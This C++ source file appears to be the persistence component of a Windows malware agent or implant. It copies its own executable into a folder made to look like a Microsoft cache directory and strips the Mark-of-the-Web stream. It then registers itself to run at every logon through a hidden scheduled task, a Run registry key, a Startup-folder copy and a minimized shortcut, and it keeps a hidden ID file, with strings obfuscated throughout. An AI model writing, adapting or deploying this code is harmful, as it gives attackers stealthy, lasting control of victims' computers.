#include "agent.h"

#include <objbase.h>
#include <shlobj.h>
#include <shobjidl.h>
#include <wincrypt.h>
#include <taskschd.h>

#pragma comment(lib, "advapi32.lib")

#include <string>
#include <vector>

#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "ole32.lib")

static std::string run_subkey() {
    return OBFS("Software\\Microsoft\\Windows\\CurrentVersion\\Run");
}

static std::string safe_name(const std::string& raw) {
    std::string o;
    o.reserve(raw.size());
    for (unsigned char c : raw) {
        if ((c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9')
            || c == '-' || c == '_' || c == '.') {
            o.push_back(static_cast<char>(c));
        }
    }
    if (o.empty()) {
        o = OBFS("Cache");
    }
    if (o.size() > 72) {
        o.resize(72);
    }
    return o;
}

static std::string folder_csidl(int csidl) {
    char buf[MAX_PATH] = {};
    if (SHGetFolderPathA(nullptr, csidl, nullptr, 0, buf) == S_OK && buf[0]) {
        return buf;
    }
    return {};
}

static std::string persist_cache_dir() {
    std::string base;
    char buf[MAX_PATH] = {};
    const std::string env = agent_hidden_a(AGENT_HID_ENV_APPDATA);
    if (!env.empty()) {
        DWORD n = GetEnvironmentVariableA(env.c_str(), buf, MAX_PATH);
        if (n > 0 && n < MAX_PATH) {
            base.assign(buf, n);
        }
    }
    if (base.empty()) {
        base = folder_csidl(0x1C); // CSIDL_LOCAL_APPDATA
    }
    if (base.empty()) {
        DWORD n = GetEnvironmentVariableA("LOCALAPPDATA", buf, MAX_PATH);
        if (n > 0 && n < MAX_PATH) {
            base.assign(buf, n);
        }
    }
    if (base.empty()) {
        DWORD n = GetTempPathA(MAX_PATH, buf);
        if (n > 0 && n < MAX_PATH) {
            base.assign(buf, n);
        }
    }
    while (!base.empty() && (base.back() == '\\' || base.back() == '/')) {
        base.pop_back();
    }
    if (base.empty()) {
        return {};
    }
    std::string tail = agent_hidden_a(AGENT_HID_CACHE_DIR);
    if (tail.empty()) {
        tail = OBFS("\\Microsoft\\Windows\\Caches");
    }
    if (tail.front() != '\\' && tail.front() != '/') {
        tail.insert(tail.begin(), '\\');
    }
    return base + tail;
}

std::string agent_self_path() {
    wchar_t buf[32768] = {};
    DWORD n = GetModuleFileNameW(nullptr, buf, 32768);
    if (n == 0 || n >= 32768) {
        return {};
    }
    std::string p = wide_to_utf8(std::wstring(buf, n));
    if (p.rfind("\\\\?\\", 0) == 0) {
        p.erase(0, 4);
    }
    return p;
}

static bool persist_is_file(const std::string& path) {
    if (path.empty()) {
        return false;
    }
    DWORD attr = GetFileAttributesA(path.c_str());
    return attr != INVALID_FILE_ATTRIBUTES && (attr & FILE_ATTRIBUTE_DIRECTORY) == 0;
}

static bool persist_ensure_dir(const std::string& dir) {
    if (dir.empty()) {
        return false;
    }
    if (sys_is_dir(dir.c_str())) {
        return true;
    }
    std::string cur;
    cur.reserve(dir.size());
    for (size_t i = 0; i < dir.size(); ++i) {
        cur.push_back(dir[i]);
        if (dir[i] == '\\' || dir[i] == '/' || i + 1 == dir.size()) {
            if (cur.size() > 3) {
                sys_mkdir(cur.c_str());
                CreateDirectoryA(cur.c_str(), nullptr);
            }
        }
    }
    return sys_is_dir(dir.c_str());
}

static std::string persist_dest(const std::string& file_token) {
    std::string dir = persist_cache_dir();
    std::string name = safe_name(file_token);
    if (dir.empty() || name.empty()) {
        return {};
    }
    if (name.size() < 4 || name.compare(name.size() - 4, 4, OBFS(".exe")) != 0) {
        name += OBFS(".exe");
    }
    return dir + "\\" + name;
}

static bool persist_copy_self(const std::string& dest) {
    const std::string self = agent_self_path();
    if (self.empty() || dest.empty()) {
        return false;
    }
    if (lstrcmpiA(self.c_str(), dest.c_str()) == 0) {
        return persist_is_file(dest);
    }
    if (sys_copy_file(self.c_str(), dest.c_str()) && persist_is_file(dest)) {
        return true;
    }
    if (CopyFileA(self.c_str(), dest.c_str(), FALSE) && persist_is_file(dest)) {
        return true;
    }
    std::wstring wself = utf8_to_wide(self);
    std::wstring wdest = utf8_to_wide(dest);
    if (CopyFileW(wself.c_str(), wdest.c_str(), FALSE) && persist_is_file(dest)) {
        return true;
    }
    return persist_is_file(dest);
}

static std::string quoted_path(const std::string& path) {
    if (path.empty()) {
        return path;
    }
    if (path.front() == '"') {
        return path;
    }
    return "\"" + path + "\"";
}

static bool reg_run_set(const std::string& name, const std::string& exe_path) {
    if (name.empty() || exe_path.empty()) {
        return false;
    }
    HKEY hk = nullptr;
    const std::string sub = run_subkey();
    if (RegCreateKeyExA(HKEY_CURRENT_USER, sub.c_str(), 0, nullptr,
            REG_OPTION_NON_VOLATILE, KEY_SET_VALUE | KEY_QUERY_VALUE, nullptr, &hk, nullptr) != ERROR_SUCCESS) {
        return false;
    }
    const std::string val = quoted_path(exe_path);
    LONG r = RegSetValueExA(hk, name.c_str(), 0, REG_SZ,
        reinterpret_cast<const BYTE*>(val.c_str()),
        static_cast<DWORD>(val.size() + 1));
    char check[4096] = {};
    DWORD sz = sizeof(check);
    DWORD type = 0;
    const bool ok = r == ERROR_SUCCESS
        && RegQueryValueExA(hk, name.c_str(), nullptr, &type, reinterpret_cast<LPBYTE>(check), &sz) == ERROR_SUCCESS
        && type == REG_SZ;
    RegCloseKey(hk);
    return ok;
}

static bool reg_run_has(const std::string& name) {
    if (name.empty()) {
        return false;
    }
    HKEY hk = nullptr;
    if (RegOpenKeyExA(HKEY_CURRENT_USER, run_subkey().c_str(), 0, KEY_QUERY_VALUE, &hk) != ERROR_SUCCESS) {
        return false;
    }
    DWORD type = 0;
    DWORD sz = 0;
    LONG r = RegQueryValueExA(hk, name.c_str(), nullptr, &type, nullptr, &sz);
    RegCloseKey(hk);
    return r == ERROR_SUCCESS && type == REG_SZ && sz > 1;
}

static bool reg_run_del(const std::string& name) {
    if (name.empty()) {
        return false;
    }
    HKEY hk = nullptr;
    if (RegOpenKeyExA(HKEY_CURRENT_USER, run_subkey().c_str(), 0, KEY_SET_VALUE, &hk) != ERROR_SUCCESS) {
        return false;
    }
    RegDeleteValueA(hk, name.c_str());
    RegCloseKey(hk);
    return true;
}

static std::string startup_dir() {
    std::string d = folder_csidl(0x07); // CSIDL_STARTUP
    if (d.empty()) {
        char buf[MAX_PATH] = {};
        DWORD n = GetEnvironmentVariableA("APPDATA", buf, MAX_PATH);
        if (n > 0 && n < MAX_PATH) {
            d = std::string(buf, n) + OBFS("\\Microsoft\\Windows\\Start Menu\\Programs\\Startup");
        }
    }
    return d;
}

static std::string startup_exe_path(const std::string& name) {
    std::string dir = startup_dir();
    if (dir.empty()) {
        return {};
    }
    return dir + "\\" + safe_name(name) + OBFS(".exe");
}

static std::string startup_lnk_path(const std::string& name) {
    std::string dir = startup_dir();
    if (dir.empty()) {
        return {};
    }
    return dir + "\\" + safe_name(name) + OBFS(".lnk");
}

static bool startup_copy_exe(const std::string& name, const std::string& exe_path) {
    const std::string dest = startup_exe_path(name);
    if (dest.empty() || exe_path.empty()) {
        return false;
    }
    if (lstrcmpiA(exe_path.c_str(), dest.c_str()) == 0) {
        return persist_is_file(dest);
    }
    if (sys_copy_file(exe_path.c_str(), dest.c_str()) && persist_is_file(dest)) {
        return true;
    }
    return CopyFileA(exe_path.c_str(), dest.c_str(), FALSE) && persist_is_file(dest);
}

static bool startup_shortcut(const std::string& name, const std::string& exe_path) {
    const std::string lnk = startup_lnk_path(name);
    if (lnk.empty() || exe_path.empty()) {
        return false;
    }
    HRESULT need = CoInitializeEx(nullptr, COINIT_APARTMENTTHREADED);
    const bool inited = SUCCEEDED(need) || need == RPC_E_CHANGED_MODE;
    IShellLinkW* psl = nullptr;
    HRESULT hr = CoCreateInstance(CLSID_ShellLink, nullptr, CLSCTX_INPROC_SERVER,
        IID_IShellLinkW, reinterpret_cast<void**>(&psl));
    bool ok = false;
    if (SUCCEEDED(hr) && psl) {
        std::wstring wexe = utf8_to_wide(exe_path);
        std::wstring wlnk = utf8_to_wide(lnk);
        psl->SetPath(wexe.c_str());
        psl->SetShowCmd(SW_SHOWMINNOACTIVE);
        IPersistFile* ppf = nullptr;
        hr = psl->QueryInterface(IID_IPersistFile, reinterpret_cast<void**>(&ppf));
        if (SUCCEEDED(hr) && ppf) {
            ok = SUCCEEDED(ppf->Save(wlnk.c_str(), TRUE));
            ppf->Release();
        }
        psl->Release();
    }
    if (need == S_OK) {
        CoUninitialize();
    }
    (void)inited;
    return ok && persist_is_file(lnk);
}

static BSTR bstr_utf8(const std::string& s) {
    std::wstring w = utf8_to_wide(s);
    return SysAllocString(w.c_str());
}

static bool task_com_register(const std::string& name, const std::string& exe_path) {
    if (name.empty() || exe_path.empty()) {
        return false;
    }
    HRESULT need = CoInitializeEx(nullptr, COINIT_MULTITHREADED);
    ITaskService* svc = nullptr;
    HRESULT hr = CoCreateInstance(CLSID_TaskScheduler, nullptr, CLSCTX_INPROC_SERVER,
        IID_ITaskService, reinterpret_cast<void**>(&svc));
    bool ok = false;
    if (SUCCEEDED(hr) && svc) {
        VARIANT ev[4];
        for (int i = 0; i < 4; ++i) {
            VariantInit(&ev[i]);
        }
        if (SUCCEEDED(svc->Connect(ev[0], ev[1], ev[2], ev[3]))) {
            ITaskFolder* folder = nullptr;
            BSTR root = SysAllocString(L"\\");
            if (SUCCEEDED(svc->GetFolder(root, &folder)) && folder) {
                ITaskDefinition* def = nullptr;
                if (SUCCEEDED(svc->NewTask(0, &def)) && def) {
                    ITaskSettings* set = nullptr;
                    if (SUCCEEDED(def->get_Settings(&set)) && set) {
                        set->put_Hidden(VARIANT_TRUE);
                        set->put_StartWhenAvailable(VARIANT_TRUE);
                        set->put_DisallowStartIfOnBatteries(VARIANT_FALSE);
                        set->put_StopIfGoingOnBatteries(VARIANT_FALSE);
                        set->put_AllowDemandStart(VARIANT_TRUE);
                        set->Release();
                    }
                    ITriggerCollection* trigs = nullptr;
                    if (SUCCEEDED(def->get_Triggers(&trigs)) && trigs) {
                        ITrigger* trig = nullptr;
                        if (SUCCEEDED(trigs->Create(TASK_TRIGGER_LOGON, &trig)) && trig) {
                            trig->Release();
                        }
                        trigs->Release();
                    }
                    IActionCollection* acts = nullptr;
                    if (SUCCEEDED(def->get_Actions(&acts)) && acts) {
                        IAction* act = nullptr;
                        if (SUCCEEDED(acts->Create(TASK_ACTION_EXEC, &act)) && act) {
                            IExecAction* ex = nullptr;
                            if (SUCCEEDED(act->QueryInterface(IID_IExecAction, reinterpret_cast<void**>(&ex))) && ex) {
                                BSTR path = bstr_utf8(exe_path);
                                ex->put_Path(path);
                                SysFreeString(path);
                                ex->Release();
                            }
                            act->Release();
                        }
                        acts->Release();
                    }
                    BSTR tn = bstr_utf8(name);
                    VARIANT logon, pass, sddl;
                    VariantInit(&logon);
                    VariantInit(&pass);
                    VariantInit(&sddl);
                    IRegisteredTask* reg = nullptr;
                    hr = folder->RegisterTaskDefinition(tn, def, TASK_CREATE_OR_UPDATE,
                        logon, pass, TASK_LOGON_INTERACTIVE_TOKEN, sddl, &reg);
                    ok = SUCCEEDED(hr);
                    if (reg) {
                        reg->Release();
                    }
                    SysFreeString(tn);
                    def->Release();
                }
                folder->Release();
            }
            SysFreeString(root);
        }
        svc->Release();
    }
    if (need == S_OK) {
        CoUninitialize();
    }
    return ok;
}

static bool task_com_has(const std::string& name) {
    if (name.empty()) {
        return false;
    }
    HRESULT need = CoInitializeEx(nullptr, COINIT_MULTITHREADED);
    ITaskService* svc = nullptr;
    bool ok = false;
    if (SUCCEEDED(CoCreateInstance(CLSID_TaskScheduler, nullptr, CLSCTX_INPROC_SERVER,
            IID_ITaskService, reinterpret_cast<void**>(&svc))) && svc) {
        VARIANT ev[4];
        for (int i = 0; i < 4; ++i) {
            VariantInit(&ev[i]);
        }
        if (SUCCEEDED(svc->Connect(ev[0], ev[1], ev[2], ev[3]))) {
            ITaskFolder* folder = nullptr;
            BSTR root = SysAllocString(L"\\");
            if (SUCCEEDED(svc->GetFolder(root, &folder)) && folder) {
                BSTR tn = bstr_utf8(name);
                IRegisteredTask* t = nullptr;
                if (SUCCEEDED(folder->GetTask(tn, &t)) && t) {
                    ok = true;
                    t->Release();
                }
                SysFreeString(tn);
                folder->Release();
            }
            SysFreeString(root);
        }
        svc->Release();
    }
    if (need == S_OK) {
        CoUninitialize();
    }
    return ok;
}

static void task_com_delete(const std::string& name) {
    if (name.empty()) {
        return;
    }
    HRESULT need = CoInitializeEx(nullptr, COINIT_MULTITHREADED);
    ITaskService* svc = nullptr;
    if (SUCCEEDED(CoCreateInstance(CLSID_TaskScheduler, nullptr, CLSCTX_INPROC_SERVER,
            IID_ITaskService, reinterpret_cast<void**>(&svc))) && svc) {
        VARIANT ev[4];
        for (int i = 0; i < 4; ++i) {
            VariantInit(&ev[i]);
        }
        if (SUCCEEDED(svc->Connect(ev[0], ev[1], ev[2], ev[3]))) {
            ITaskFolder* folder = nullptr;
            BSTR root = SysAllocString(L"\\");
            if (SUCCEEDED(svc->GetFolder(root, &folder)) && folder) {
                BSTR tn = bstr_utf8(name);
                folder->DeleteTask(tn, 0);
                SysFreeString(tn);
                folder->Release();
            }
            SysFreeString(root);
        }
        svc->Release();
    }
    if (need == S_OK) {
        CoUninitialize();
    }
}

bool agent_persist_ok(const std::string& task_name, const std::string& file_token) {
    const std::string dest = persist_dest(file_token);
    if (!persist_is_file(dest) && !persist_is_file(startup_exe_path(task_name))) {
        return false;
    }
    return reg_run_has(task_name) || persist_is_file(startup_lnk_path(task_name))
        || persist_is_file(startup_exe_path(task_name)) || task_com_has(task_name);
}

bool agent_persist_try(const std::string& task_name, const std::string& file_token, int want) {
    (void)want;
    if (task_name.empty() || file_token.empty()) {
        return false;
    }
    if (agent_persist_ok(task_name, file_token)) {
        return true;
    }
    std::string dest = persist_dest(file_token);
    if (dest.empty()) {
        dest = persist_dest(safe_name(file_token));
    }
    if (dest.empty()) {
        return false;
    }
    if (!persist_ensure_dir(persist_cache_dir())) {
        dest = startup_exe_path(task_name);
        if (dest.empty()) {
            return false;
        }
    } else if (!persist_copy_self(dest)) {
        dest = agent_self_path();
        if (dest.empty()) {
            return false;
        }
    }
    const std::string ads = dest + OBFS(":Zone.Identifier");
    sys_delete_file(ads.c_str());
    DeleteFileA(ads.c_str());

    bool ok = false;
    if (task_com_register(task_name, dest)) {
        ok = true;
    }
    if (reg_run_set(task_name, dest)) {
        ok = true;
    }
    if (startup_copy_exe(task_name, dest)) {
        ok = true;
    }
    if (startup_shortcut(task_name, dest)) {
        ok = true;
    }
    return ok || agent_persist_ok(task_name, file_token);
}

static std::string agent_id_file() {
    std::string dir = persist_cache_dir();
    if (dir.empty()) {
        return {};
    }
    return dir + OBFS("\\ieid");
}

static std::string agent_id_read_file() {
    const std::string path = agent_id_file();
    if (path.empty()) {
        return {};
    }
    HANDLE h = CreateFileA(path.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) {
        return {};
    }
    char buf[80] = {};
    DWORD n = 0;
    const BOOL ok = ReadFile(h, buf, 64, &n, nullptr);
    CloseHandle(h);
    if (!ok || n == 0) {
        return {};
    }
    std::string id(buf, n);
    std::string out;
    for (unsigned char c : id) {
        if ((c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9')) {
            out.push_back(static_cast<char>(c));
        }
    }
    return out.size() >= 16 ? out : std::string();
}

static void agent_id_write_file(const std::string& id) {
    if (id.empty()) {
        return;
    }
    std::string dir = persist_cache_dir();
    if (dir.empty() || !persist_ensure_dir(dir)) {
        return;
    }
    const std::string path = agent_id_file();
    HANDLE h = CreateFileA(path.c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS, FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) {
        return;
    }
    DWORD w = 0;
    WriteFile(h, id.data(), (DWORD)id.size(), &w, nullptr);
    CloseHandle(h);
}

static std::string agent_id_new() {
    unsigned char raw[12] = {};
    HCRYPTPROV prov = 0;
    if (CryptAcquireContextA(&prov, nullptr, nullptr, PROV_RSA_FULL, CRYPT_VERIFYCONTEXT)) {
        CryptGenRandom(prov, sizeof(raw), raw);
        CryptReleaseContext(prov, 0);
    } else {
        const DWORD t = GetTickCount();
        const DWORD p = GetCurrentProcessId();
        raw[0] = (unsigned char)t;
        raw[1] = (unsigned char)(t >> 8);
        raw[2] = (unsigned char)(t >> 16);
        raw[3] = (unsigned char)(t >> 24);
        raw[4] = (unsigned char)p;
        raw[5] = (unsigned char)(p >> 8);
        raw[6] = (unsigned char)(p >> 16);
        raw[7] = (unsigned char)(p >> 24);
        raw[8] = (unsigned char)(t >> 8);
        raw[9] = (unsigned char)p;
        raw[10] = (unsigned char)(t >> 16);
        raw[11] = (unsigned char)(p >> 8);
    }
    static const char* hex = "0123456789abcdef";
    std::string id(24, '0');
    for (int i = 0; i < 12; ++i) {
        id[i * 2] = hex[(raw[i] >> 4) & 0xF];
        id[i * 2 + 1] = hex[raw[i] & 0xF];
    }
    return id;
}

void agent_id_remember(const AgentConfig& cfg) {
    if (cfg.agent_id.size() >= 16) {
        agent_id_write_file(cfg.agent_id);
    }
}

void agent_id_ensure(AgentConfig& cfg) {
    if (cfg.agent_id.size() >= 16) {
        agent_id_write_file(cfg.agent_id);
        return;
    }
    cfg.agent_id = agent_id_read_file();
    if (cfg.agent_id.size() >= 16) {
        return;
    }
    cfg.agent_id = agent_id_new();
    agent_id_write_file(cfg.agent_id);
}

bool agent_persist_remove(const std::string& task_name, const std::string& file_token) {
    if (!task_name.empty()) {
        task_com_delete(task_name);
        reg_run_del(task_name);
        const std::string lnk = startup_lnk_path(task_name);
        const std::string exe = startup_exe_path(task_name);
        if (!lnk.empty()) {
            sys_delete_file(lnk.c_str());
            DeleteFileA(lnk.c_str());
        }
        if (!exe.empty()) {
            sys_delete_file(exe.c_str());
            DeleteFileA(exe.c_str());
        }
    }
    const std::string dest = persist_dest(file_token);
    if (!dest.empty()) {
        const std::string ads = dest + OBFS(":Zone.Identifier");
        sys_delete_file(ads.c_str());
        sys_delete_file(dest.c_str());
        DeleteFileA(dest.c_str());
    }
    return true;
}
